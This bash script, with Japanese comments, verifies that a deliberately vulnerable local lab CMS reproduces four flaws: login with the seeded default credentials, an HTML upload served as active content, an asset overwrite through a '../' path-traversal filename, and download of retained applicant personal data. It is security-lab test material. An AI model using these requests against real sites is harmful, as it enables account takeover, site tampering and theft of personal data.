#!/usr/bin/env bash
# main（脆弱構成）で4層の穴を1つずつ確認する検証スクリプト。1件でも期待どおりでなければ終了コード 1。
set -euo pipefail

cd "$(dirname "$0")/.."
if [[ -z "${LAB_PORT:-}" && -f .env ]]; then
  env_port="$(grep -E '^[[:space:]]*LAB_PORT=' .env | tail -n1 | cut -d= -f2- | tr -d '[:space:]"'\''' || true)"
  if [[ -n "$env_port" ]]; then
    LAB_PORT="$env_port"
  fi
fi
PORT="${LAB_PORT:-24580}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-portal-cms-lab"
EXPECTED_VARIANT="vulnerable-main"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT
RUN_ID="$(python3 -c 'import secrets; print(secrets.token_hex(4))')"

echo "=== [0] Waiting for ${SERVICE_ID} (${EXPECTED_VARIANT}) on ${BASE_URL}/ready ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-portal-cms-lab" else 1)' 2>/dev/null; then
    if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("variant")=="vulnerable-main" else 1)' 2>/dev/null; then
      ready_ok=1
      break
    fi
    echo "ERROR: ${SERVICE_ID} on ${BASE_URL} is not variant=${EXPECTED_VARIANT} (resp=${resp})" >&2
    exit 1
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

echo "=== [1] Layer 1: management console reachable from the public entrance with the seeded initial secret ==="
code="$(curl -sS -o "$TMP_DIR/login.json" -w '%{http_code}' -m 5 -H 'Content-Type: application/json' \
  -d '{"username":"lab_admin","password":"admin"}' "${BASE_URL}/cms/admin/login")"
if [[ "$code" != "200" ]]; then
  echo "FAIL: expected HTTP 200 for the seeded weak console secret on the public entrance, got ${code}" >&2
  exit 1
fi
TOKEN="$(python3 - "$TMP_DIR/login.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
t = d.get("token") if isinstance(d, dict) else None
if not isinstance(t, str) or len(t) < 16:
    sys.exit("FAIL: login response has no session token")
print(t)
PY
)"
echo "REPRODUCED [1]: public entrance reached the console and the seeded weak secret issued a session."

echo "=== [2] Layer 2: console file registration writes active content into the public area ==="
MARK="injected-${RUN_ID}"
code="$(curl -sS -o "$TMP_DIR/up.json" -w '%{http_code}' -m 5 -X PUT \
  -H "Authorization: Bearer ${TOKEN}" --data-binary "<!doctype html><h1>${MARK}</h1>" \
  "${BASE_URL}/cms/admin/files?name=${MARK}.html")"
if [[ "$code" != "201" ]]; then
  echo "FAIL: expected HTTP 201 when the console stored an .html file, got ${code}" >&2
  exit 1
fi
served="$(curl -sS -o "$TMP_DIR/served.txt" -w '%{http_code}' -m 5 "${BASE_URL}/uploads/${MARK}.html")"
ctype="$(curl -sS -o /dev/null -w '%{content_type}' -m 5 "${BASE_URL}/uploads/${MARK}.html")"
if [[ "$served" != "200" ]] || ! grep -q "$MARK" "$TMP_DIR/served.txt" || [[ "$ctype" != text/html* ]]; then
  echo "FAIL: expected the stored .html to be served as text/html on the public area (code=${served}, type=${ctype})" >&2
  exit 1
fi
echo "REPRODUCED [2]: console-registered .html is served as active text/html from /uploads/."

echo "=== [3] Layer 3: path traversal from file registration overwrites a shared public asset ==="
PAYLOAD="tampered-${RUN_ID}"
code="$(curl -sS -o "$TMP_DIR/trav.json" -w '%{http_code}' -m 5 -X PUT \
  -H "Authorization: Bearer ${TOKEN}" --data-binary "/*${PAYLOAD}*/" \
  "${BASE_URL}/cms/admin/files?name=../assets/site.js")"
if [[ "$code" != "201" ]]; then
  echo "FAIL: expected HTTP 201 for the traversal file name, got ${code}" >&2
  exit 1
fi
if ! curl -fsS -m 5 "${BASE_URL}/assets/site.js" | grep -q "$PAYLOAD"; then
  echo "FAIL: expected the shared /assets/site.js to be overwritten via ../ traversal" >&2
  exit 1
fi
echo "REPRODUCED [3]: '../assets/site.js' traversal overwrote a shared published asset."

echo "=== [4] Layer 4: retired-event applicant records (personal data) still retained and downloadable ==="
curl -fsS -m 5 -H "Authorization: Bearer ${TOKEN}" "${BASE_URL}/cms/admin/applicants" > "$TMP_DIR/app.json"
python3 - "$TMP_DIR/app.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
items = d.get("items", [])
retired = [x for x in items if x.get("event_code") in ("EV-2016", "EV-2019", "EV-2023")]
if not retired:
    sys.exit("FAIL: expected retired-event applicant data to still be present")
if not any(x.get("full_name") and x.get("email") for x in retired):
    sys.exit("FAIL: expected retired records to still carry name and email")
print(f"REPRODUCED [4]: {len(retired)} applicant records from retired events are still retained and readable.")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
